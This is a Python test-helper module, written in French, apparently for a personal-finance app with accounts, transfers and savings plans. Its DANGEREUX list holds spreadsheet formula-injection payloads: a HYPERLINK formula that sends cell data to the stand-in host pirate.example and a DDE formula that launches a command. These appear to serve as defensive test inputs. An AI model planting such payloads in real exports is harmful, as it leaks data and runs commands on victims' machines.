"""Aides des tests, une par fichier ; ré-exportées ici : from aides import texte, op…"""
from .plan_essai import plan_essai  # noqa: E402,F401
from .chemin_plan import chemin_plan  # noqa: E402,F401
from .copie import copie  # noqa: E402,F401
from .op import op  # noqa: E402,F401
from .ops_du_plan import ops_du_plan  # noqa: E402,F401
from .texte import texte  # noqa: E402,F401
from .etat_avec_compte import etat_avec_compte  # noqa: E402,F401
from .Reponse import Reponse  # noqa: E402,F401
from .pem_rsa import pem_rsa  # noqa: E402,F401
from .horloge import horloge  # noqa: E402,F401
from .connecter import connecter  # noqa: E402,F401

F2027, F2026 = chemin_plan(2027), chemin_plan(2026)

VIR = {"date": "2026-04-01", "montant": "25,5", "de": "Compte courant", "vers": "Livret A", "remarque": " épargne "}

DANGEREUX = ['=HYPERLINK("http://pirate.example/?"&A1,"Clique")', "=cmd|' /C calc'!A0", "=1+1"]
